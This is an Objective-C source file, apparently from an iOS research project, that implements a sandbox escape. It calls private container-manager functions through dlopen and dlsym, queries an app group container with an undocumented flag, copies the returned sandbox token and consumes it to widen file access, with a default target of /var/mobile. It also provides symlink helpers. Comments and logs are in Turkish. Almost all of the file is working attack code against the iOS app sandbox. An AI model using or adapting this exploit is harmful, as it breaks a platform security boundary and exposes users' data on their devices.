#import <Foundation/Foundation.h>
#include <dlfcn.h>
#include <stdlib.h>
#include <string.h>
#include <sys/stat.h>
#include <unistd.h>

#if __has_include(<xpc/xpc.h>)
#include <xpc/xpc.h>
#else
typedef void *xpc_object_t;
extern xpc_object_t xpc_string_create(const char *string);
#endif

#include "sandbox_escape.h"
#include "AppGroupManager.h"

typedef void *(*container_query_create_fn)(void);
typedef void (*container_query_set_class_fn)(void *, uint64_t);
typedef void (*container_query_set_identifiers_fn)(void *, xpc_object_t);
typedef void (*container_query_set_flags_fn)(void *, uint64_t);
typedef void (*container_query_set_part_fn)(void *, uint64_t);
typedef void *(*container_query_get_single_result_fn)(void *);
typedef void (*container_query_free_fn)(void *);
typedef char *(*container_copy_sandbox_token_fn)(void *);
typedef int64_t (*sandbox_extension_consume_fn)(const char *);
typedef int (*sandbox_extension_release_fn)(int64_t);

static NSString *_currentGroup = nil;
static NSString *_fallbackBaseDir = nil;

static NSString *active_group_id(void) {
    return (_currentGroup.length > 0) ? _currentGroup : @"group.com.research.iosinterface";
}

static NSString *ensure_fallback_workspace(void) {
    if (_fallbackBaseDir.length > 0) return _fallbackBaseDir;
    NSString *baseDir = [NSTemporaryDirectory() stringByAppendingPathComponent:@"se_workspace"];
    [[NSFileManager defaultManager] createDirectoryAtPath:baseDir
                              withIntermediateDirectories:YES
                                               attributes:nil
                                                    error:nil];
    _fallbackBaseDir = baseDir;
    return _fallbackBaseDir;
}

static int64_t run_worse_query_container_step(NSString *groupId) {
    NSFileManager *files = [NSFileManager defaultManager];
    NSURL *groupRoot = [files containerURLForSecurityApplicationGroupIdentifier:groupId];
    if (!groupRoot) {
        NSLog(@"[SE/worse_query] App Group yok/erişilemiyor (%@) -> ücretsiz imzada normal.", groupId);
        return -1;
    }

    void *mgr = dlopen("/usr/lib/system/libsystem_containermanager.dylib", RTLD_NOW | RTLD_LOCAL);
    if (!mgr) return -2;

    container_query_create_fn query_create = (container_query_create_fn)dlsym(mgr, "container_query_create");
    container_query_set_class_fn query_set_class = (container_query_set_class_fn)dlsym(mgr, "container_query_set_class");
    container_query_set_identifiers_fn query_set_group_identifiers = (container_query_set_identifiers_fn)dlsym(mgr, "container_query_set_group_identifiers");
    container_query_set_flags_fn query_set_flags = (container_query_set_flags_fn)dlsym(mgr, "container_query_operation_set_flags");
    container_query_set_part_fn query_set_part = (container_query_set_part_fn)dlsym(mgr, "container_query_operation_set_part");
    container_query_get_single_result_fn query_get_single_result = (container_query_get_single_result_fn)dlsym(mgr, "container_query_get_single_result");
    container_query_free_fn query_free = (container_query_free_fn)dlsym(mgr, "container_query_free");
    container_copy_sandbox_token_fn copy_sandbox_token = (container_copy_sandbox_token_fn)dlsym(mgr, "container_copy_sandbox_token");
    sandbox_extension_consume_fn ext_consume = (sandbox_extension_consume_fn)dlsym(RTLD_DEFAULT, "sandbox_extension_consume");

    if (!query_create || !query_set_class || !query_set_group_identifiers ||
        !query_set_flags || !query_set_part || !query_get_single_result ||
        !query_free || !copy_sandbox_token) {
        dlclose(mgr);
        return -2;
    }

    void *query = query_create();
    if (!query) {
        dlclose(mgr);
        return -3;
    }

    xpc_object_t identifier = xpc_string_create(groupId.UTF8String);
    query_set_group_identifiers(query, identifier);
    query_set_class(query, 7);
    query_set_part(query, 3);
    query_set_flags(query, 0x0000008000000000ULL);

    void *result = query_get_single_result(query);
    int64_t outHandle = -5;
    if (result) {
        char *token = copy_sandbox_token(result);
        if (token) {
            outHandle = ext_consume ? ext_consume(token) : 1;
            free(token);
        } else {
            outHandle = -6;
        }
    }

    // ARC altında xpc_object_t OS_xpc_object olarak yönetilir; manuel xpc_release ARC hatası verir.
    identifier = nil;

    query_free(query);
    dlclose(mgr);
    return outHandle;
}

int64_t se_init(const char *target_path) {
    NSString *targetStr = target_path ? [NSString stringWithUTF8String:target_path] : @"/var/mobile";
    NSString *grp = active_group_id();
    NSLog(@"[SE] se_init (worse_query modu) hedef=%@ grup=%@", targetStr, grp);

    int64_t wqHandle = run_worse_query_container_step(grp);
    if (wqHandle >= 0) {
        NSLog(@"[SE] worse_query handle=%lld", wqHandle);
        return wqHandle;
    }

    NSString *baseDir = ensure_fallback_workspace();
    if (!baseDir) return -4;
    NSLog(@"[SE] Fallback çalışma alanı aktif: %@", baseDir);
    return 1;
}

bool se_create_symlink(const char *target_path, const char *link_path) {
    if (!target_path || !link_path) return false;

    AppGroupManager *manager = [AppGroupManager managerWithGroup:active_group_id()];
    if (manager) {
        return [manager createSymbolicLinkAtPath:@(link_path)
                             withDestinationPath:@(target_path)
                                           error:nil];
    }

    NSString *baseDir = ensure_fallback_workspace();
    NSString *linkStr = @(link_path);
    NSString *finalLink = [linkStr isAbsolutePath] ? linkStr : [baseDir stringByAppendingPathComponent:linkStr];

    NSFileManager *fm = [NSFileManager defaultManager];
    [fm removeItemAtPath:finalLink error:nil];
    return [fm createSymbolicLinkAtPath:finalLink
                    withDestinationPath:@(target_path)
                                  error:nil];
}

bool se_remove_symlink(const char *link_path) {
    if (!link_path) return false;

    AppGroupManager *manager = [AppGroupManager managerWithGroup:active_group_id()];
    if (manager) {
        NSError *error = nil;
        return [manager removeItemAtPath:@(link_path) error:&error];
    }

    NSString *baseDir = ensure_fallback_workspace();
    NSString *linkStr = @(link_path);
    NSString *finalLink = [linkStr isAbsolutePath] ? linkStr : [baseDir stringByAppendingPathComponent:linkStr];

    NSError *error = nil;
    BOOL removed = [[NSFileManager defaultManager] removeItemAtPath:finalLink error:&error];
    return removed || (error.code == NSFileNoSuchFileError);
}

const char *se_get_group(void) {
    NSString *grp = active_group_id();
    return grp.UTF8String;
}

bool se_set_group(const char *group_id) {
    if (!group_id || group_id[0] == '\0') return false;
    _currentGroup = [NSString stringWithUTF8String:group_id];
    return true;
}

void se_release(int64_t handle) {
    if (handle <= 2) return;
    sandbox_extension_release_fn release_extension =
        (sandbox_extension_release_fn)dlsym(RTLD_DEFAULT, "sandbox_extension_release");
    if (release_extension) {
        release_extension(handle);
    }
}

NSArray<NSString *> *se_find_paths(const char *filter, uint64_t max_inode) {
    (void)max_inode;
    NSMutableArray<NSString *> *paths = [NSMutableArray array];
    NSString *filterStr = (filter && filter[0] != '\0') ? [NSString stringWithUTF8String:filter] : nil;

    NSString *baseDir = ensure_fallback_workspace();
    NSArray<NSString *> *entries = [[NSFileManager defaultManager] contentsOfDirectoryAtPath:baseDir error:nil];
    for (NSString *entry in entries) {
        NSString *fullPath = [baseDir stringByAppendingPathComponent:entry];
        if (!filterStr || [fullPath containsString:filterStr]) {
            [paths addObject:fullPath];
        }
    }
    return [paths copy];
}
